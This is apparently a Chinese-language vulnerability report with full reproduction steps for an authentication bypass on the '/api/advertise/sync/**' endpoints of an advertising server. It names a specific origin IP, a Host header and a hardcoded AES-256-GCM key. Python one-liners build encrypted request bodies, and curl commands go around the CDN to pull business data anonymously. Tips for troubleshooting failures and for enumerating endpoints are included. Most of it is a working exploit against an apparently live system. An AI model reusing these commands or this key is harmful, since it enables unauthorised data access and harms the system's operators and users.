# ad-advertise-server `/api/advertise/sync/**` 路由族匿名绕过 token 门控

## 一句话结论
源站 IP 直连（nginx default vhost）下，`/api/advertise/sync/**` 整族 17 个同步端点（含只读/同步 GET 与同步写类 POST）被单独列入免鉴权白名单，无任何 token/Authorization 即可进入业务逻辑并匿名取回海量业务数据。该面只存在于源站直连，生产 CDN 前置同前缀返回 404。

## 前置条件
1. 已知目标源站 IP `18.138.108.53`（AWS ap-southeast-1），nginx default vhost，Host 头任意（随机域也命中）。
2. AES-256-GCM 密钥（16 字节）：
   `d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a`
   该密钥来自同管理台前端 bundle（index-BR6rGui3.js 等）硬编码，是整族管理台的统一加解密层密钥。
3. 请求体格式：`base64(nonce12 || AESGCM(key).encrypt(nonce12, plaintext, None))`，no AAD，tag 16 字节附加在密文尾部（标准 AESGCM 库默认）。
4. 无需任何账号、token、Cookie、Authorization 头。

## 原理
`ad-advertise-server` 的路由鉴权不是统一中间件，而是逐路由配置：`/api/advertise/sdk/**`、`/api/advertise/telegram/**` 等有 token 门控，而 `/api/advertise/sync/**` 被单独放进免鉴权白名单（可能是早期同步逻辑的遗留配置，或网关 default vhost 未挂任何鉴权层）。生产环境用 Cloudflare/CDN 前置时该前缀不存在（回 404），但**绕过 CDN 直连源站**即可命中外层 nginx default vhost 上 `/api/advertise` 前缀的直连路由。

对照证据（关键判据）：
- `sync` 前缀无 token → 进入业务逻辑（code:0 操作成功 / code:-1 参数校验失败）。
- 同 IP 同加密层的 `sdk/ad/request`、`telegram/webhook/receive` 无 token → 解密后 `{"code":10,"msg":"非法token"}`。
- 带有效门户 JWT 与匿名请求结果完全一致（排除 token 因子）。
- 结论：差异来自路由白名单，而非身份判定。

## 复现步骤

### 1) 构造加密请求体
```bash
python3 -c "import base64,os;from cryptography.hazmat.primitives.ciphers.aead import AESGCM;k=bytes.fromhex('d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a');n=os.urandom(12);open('body.b64','wb').write(base64.b64encode(n+AESGCM(k).encrypt(n,b'{}',None)))"
# body.b64 为约 40 字节 base64 串，形如 ZA3YCAErkKFtlHhWAnIhb7MWBTVzMXHpKAZ8/erA
```

### 2) 匿名取数（核心命中）
```bash
curl -sk -w '\n%{http_code} %{size_download}\n' \
  -X POST 'https://18.138.108.53/api/advertise/sync/getAdvertiseSupermarketList' \
  -H 'Host: officialadmin.adcs02.top' \
  -H 'Content-Type: text/plain' \
  --data-binary @body.b64
```
预期：`200 44356`，body `{"code":0,"msg":"操作成功","data":"y8NqD4YrNVI/Hxj+TDbw8VAHGLp+..."}`，data 约 44315 字符（base64 解码 33236B 业务数据）。

### 3) 验证写/同步语义端点同样无门控
```bash
curl -sk -X POST 'https://18.138.108.53/api/advertise/sync/syncAdData' \
  -H 'Host: officialadmin.adcs02.top' \
  -H 'Content-Type: text/plain' \
  --data-binary @body_empty_array.b64
```
预期：`{"code":-1,"msg":"系统繁忙，请稍后再试","data":null}` —— 已进入业务逻辑（参数校验失败而非鉴权失败）。

GET 只读端点同理：
```bash
curl -sk 'https://18.138.108.53/api/advertise/sync/syncMerchantData' -H 'Host: officialadmin.adcs02.top'
# → 200 {"code":-1,"msg":"系统繁忙，请稍后再试","data":null}
```

### 4) 门控对照（证明是白名单差异）
```bash
# 构造 sdk 端点请求体 enc({"merchantCode":"TJ","appCode":"091"})
python3 -c "import base64,os;from cryptography.hazmat.primitives.ciphers.aead import AESGCM;k=bytes.fromhex('d406afdecabaa51bf1fe059e7f9bfdd1bc5290fe9cef69932d16fefeeb1dbb2a');n=os.urandom(12);open('body_sdk.b64','wb').write(base64.b64encode(n+AESGCM(k).encrypt(n,b'{\"merchantCode\":\"TJ\",\"appCode\":\"091\"}',None)))"
curl -sk -X POST 'https://18.138.108.53/api/advertise/sdk/ad/request' \
  -H 'Host: officialadmin.adcs02.top' -H 'Content-Type: text/plain' --data-binary @body_sdk.b64
# 响应为 81B 密文，用 d406af GCM(nonce12) 解密 → {"code":10,"msg":"非法token"}
```

### 5) 生产对照（证明暴露面限定在源站直连）
```bash
curl -sk -X POST 'https://officialadmin.adcs02.top/api/advertise/sync/getAdvertiseSupermarketList' \
  -H 'Content-Type: text/plain' --data-binary @body.b64
# → 404 {"path":"/advertise/sync/getAdvertiseSupermarketList","status":404,"error":"Not Found"}
curl -sk 'https://officialadmin.adcs02.top/api/admin-api/advertise/sync/getAdvertiseSupermarketList'
# → {"code":10,"msg":"login.token.invalid"}
```

## 判据汇总
- 命中：`sync` 前缀任意端点无 token → 200 且 body 含 `code:0`/`code:-1`（业务层响应），而非 `code:10 非法token`。
- 门控对照组：同 IP `sdk/ad/request`、`telegram/webhook/receive` → 解密后 `code:10 非法token`。
- Host 无关：随机域 Host 仍命中（default vhost）。

## 失败常见原因
1. 打的是生产 CDN 前置域名（同前缀 404）——必须直连源站 IP，并指定真实 Host 头。
2. 请求体未按 `nonce12||密文||tag` 拼接（用错 nonce 长度或漏了 tag）——解密侧直接报错/返回 code:-1，注意这是参数错不是鉴权错。
3. 忘带 `Content-Type: text/plain`——服务端加密层可能按不同 body 解析路径处理。
4. 用了 443 之外端口或证书校验失败——加 `-sk`；走代理时确保代理出口能到源站 443。
5. 目标源站 IP 变更——先做 DNS/CNAME 反查或被动 DNS 确认当前源站 IP。

## 附录：已知端点族（/api/advertise/sync/** 整族 17 个）
含只读/同步 GET（syncMerchantData、onShelfAd 等）与同步写类 POST（getAdvertiseSupermarketList、syncAdData 等）。实际枚举时直接对前缀做路径发现即可，鉴权门控已全部被白名单放行。